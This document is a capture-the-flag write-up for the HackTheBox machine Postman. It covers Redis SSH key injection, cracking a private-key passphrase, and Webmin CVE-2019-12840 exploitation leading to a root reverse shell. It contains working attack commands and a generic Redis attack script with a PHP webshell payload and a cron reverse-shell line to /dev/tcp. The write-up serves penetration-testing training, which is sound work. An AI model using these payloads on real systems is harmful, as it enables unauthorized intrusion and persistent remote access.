---
description: >-
  Postman HackTheBox Easy Linux writeup covering unauthenticated Redis access,
  SSH key injection, private-key recovery, Webmin CVE-2019-12840 remote code
  execution, and root access.
icon: linux
---

# Postman HackTheBox Writeup: Redis SSH Key Injection and Webmin RCE

{% embed url="https://app.hackthebox.com/machines/postman" %}

{% hint style="warning" %}
**Skills:**

* Redis enumeration and SSH key injection
* SSH private-key passphrase recovery
* Webmin CVE-2019-12840 remote code execution
{% endhint %}

## Reconnaissance

### Workspace setup

Verify connectivity to the target and create directories for scan results, discovered content, scripts, and exploits.

```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.2.1
```

<figure><img src="../../.gitbook/assets/image (1) (1) (1).png" alt="ICMP connectivity check to the Postman target"><figcaption></figcaption></figure>

### Port discovery

Run a full TCP scan and save the results in `allPorts`.

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.2.1 -oG allPorts
```

The scan identifies four open ports:

> 22, 80, 6379, 10000

<figure><img src="../../.gitbook/assets/image (2) (1).png" alt="Nmap port discovery results"><figcaption></figcaption></figure>

### Service enumeration

Run version detection and default NSE scripts against the discovered services.

```bash
nmap -sCV -p22,80,6379,10000 10.129.2.1 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (3) (1).png" alt="Nmap service enumeration results"><figcaption></figcaption></figure>

## Initial access

### Redis enumeration

Redis is exposed on port `6379`. The following reference describes common Redis attack paths.

{% embed url="https://www.verylazytech.com/redis-port-6379" %}

Connect with `redis-cli` and use `INFO` to enumerate the instance.

```bash
redis-cli -h "10.129.2.1" -p "6379" --user '' --askpass
```

<figure><img src="../../.gitbook/assets/image (4) (1).png" alt="Redis CLI enumeration output"><figcaption></figcaption></figure>

### SSH key injection through Redis

The Redis instance permits configuration changes and database writes. Generate an SSH key pair for the `redis` user.

```bash
ssh-keygen -t rsa -f redis_key
```

<figure><img src="../../.gitbook/assets/image (5).png" alt="SSH key pair generation"><figcaption></figcaption></figure>

Format the public key with blank lines. This preserves the expected `authorized_keys` file format.

```bash
(echo -e "\n\n"; cat redis_key.pub; echo -e "\n\n") > spaced_key.txt
```

Import the formatted key into Redis.

```bash
cat spaced_key.txt | redis-cli -h 10.129.2.1 -x set ssh_key
```

Check the Redis working directory to identify the Redis user's home directory.

```bash
redis-cli -h 10.129.2.1

127.0.0.1:6379> CONFIG GET dir
```

Set the database directory to the Redis user's `.ssh` directory, write the database as `authorized_keys`, and save it.

```bash
127.0.0.1:6379> CONFIG SET dir /var/lib/redis/.ssh
OK

127.0.0.1:6379> CONFIG SET dbfilename authorized_keys
OK

127.0.0.1:6379> SAVE
OK
```

<figure><img src="../../.gitbook/assets/image (6).png" alt="Redis configuration changes for SSH key injection"><figcaption></figcaption></figure>

Connect over SSH as `redis`.

```bash
ssh -i redis_key redis@10.129.2.1
```

### Alternative Redis automation script

The following script automates Redis enumeration and several writable-directory techniques.

```bash
#!/bin/bash

TARGET=$1
METHOD=$2

if [ -z "$TARGET" ] || [ -z "$METHOD" ]; then
    echo "Usage: $0 <target-ip> <method>"
    echo "Methods: webshell, ssh, cron, info"
    exit 1
fi

case $METHOD in
    info)
        echo "[*] Gathering Redis information..."
        redis-cli -h $TARGET INFO
        redis-cli -h $TARGET CONFIG GET *
        ;;
    
    webshell)
        echo "[*] Attempting webshell upload..."
        read -p "Enter web root path: " WEBROOT
        read -p "Enter filename (e.g., shell.php): " FILENAME
        
        redis-cli -h $TARGET <<EOF
CONFIG SET dir $WEBROOT
CONFIG SET dbfilename $FILENAME
SET shell "<?php system(\$_GET['cmd']); ?>"
SAVE
EOF
        echo "[+] Webshell uploaded to http://$TARGET/$FILENAME?cmd=whoami"
        ;;
    
    ssh)
        echo "[*] Generating SSH keys..."
        ssh-keygen -t rsa -f redis_key -N ""
        (echo -e "\n\n"; cat redis_key.pub; echo -e "\n\n") > spaced_key.txt
        
        cat spaced_key.txt | redis-cli -h $TARGET -x set ssh_key
        
        redis-cli -h $TARGET <<EOF
CONFIG SET dir /var/lib/redis/.ssh
CONFIG SET dbfilename authorized_keys
SAVE
EOF
        
        echo "[+] SSH key installed. Try: ssh -i redis_key redis@$TARGET"
        ;;
    
    cron)
        echo "[*] Setting up cron job..."
        read -p "Enter your IP: " LHOST
        read -p "Enter your port: " LPORT
        
        echo -e "\n\n*/1 * * * * /bin/bash -c 'bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1'\n\n" | redis-cli -h $TARGET -x set cronpayload
        
        redis-cli -h $TARGET <<EOF
CONFIG SET dir /var/spool/cron/crontabs/
CONFIG SET dbfilename root
SAVE
EOF
        
        echo "[+] Cron job set. Start listener: nc -lvnp $LPORT"
        ;;
    
    *)
        echo "[-] Unknown method: $METHOD"
        exit 1
        ;;
esac
```

### User enumeration and private-key recovery

Enumerate interactive users. The output identifies `Matt`.

```bash
cat /etc/passwd | grep /bin/bash
```

<figure><img src="../../.gitbook/assets/image (7).png" alt="Interactive user enumeration showing Matt"><figcaption></figcaption></figure>

Search for files owned by `Matt`. The search reveals a readable backup private key in `/opt`.

```bash
find / -type f -user Matt 2>/dev/null
```

The key is stored at `/opt/id_rsa.bak`.

<figure><img src="../../.gitbook/assets/image (8).png" alt="Matt-owned private key backup"><figcaption></figcaption></figure>

Attempting to use the key prompts for a passphrase.

```bash
ssh Matt@10.129.2.1 -i id_rsa
```

<figure><img src="../../.gitbook/assets/image (9).png" alt="SSH private key passphrase prompt"><figcaption></figcaption></figure>

Convert the key to a John the Ripper hash.

```bash
ssh2john.py id_rsa > id_rsa.hash
```

Crack the passphrase with a wordlist.

```bash
john --wordlist=`fzf-wordlists` id_rsa.hash
```

The recovered passphrase is `computer2008`.

<figure><img src="../../.gitbook/assets/image (10).png" alt="John the Ripper recovering the private key passphrase"><figcaption></figcaption></figure>

Direct SSH access as `Matt` fails because the server closes the connection.

<figure><img src="../../.gitbook/assets/image (11).png" alt="Closed SSH connection for Matt"><figcaption></figcaption></figure>

## Privilege escalation

### Webmin access

The same `Matt` credentials work against the Webmin service on port `10000`.

<figure><img src="../../.gitbook/assets/image (12).png" alt="Webmin login using Matt&#x27;s credentials"><figcaption></figcaption></figure>

Webmin is vulnerable to CVE-2019-12840. The following proof of concept targets this issue.

{% embed url="https://github.com/KrE80r/webmin_cve-2019-12840_poc" %}

Confirm remote command execution with `id`.

```bash
python3 CVE-2019-12840.py -u https://10.129.2.1 -U Matt -P computer2008 -p 10000 -c 'id'
```

The command executes successfully, confirming remote code execution.

<figure><img src="../../.gitbook/assets/image (13).png" alt="Webmin remote command execution confirmation"><figcaption></figcaption></figure>

### Root shell

Start a listener.

```bash
nc -nvlp 4444
```

Use the proof of concept to request a reverse shell.

```bash
python3 CVE-2019-12840.py -u https://10.129.2.1 -U Matt -P computer2008 -p 10000 -lport 443 -lhost 10.10.14.40
```

The shell runs as `root`.

<figure><img src="../../.gitbook/assets/image (14).png" alt="Root shell on Postman"><figcaption></figcaption></figure>

Both flags are now accessible.

<figure><img src="../../.gitbook/assets/image (15).png" alt="Postman user and root flags"><figcaption></figcaption></figure>
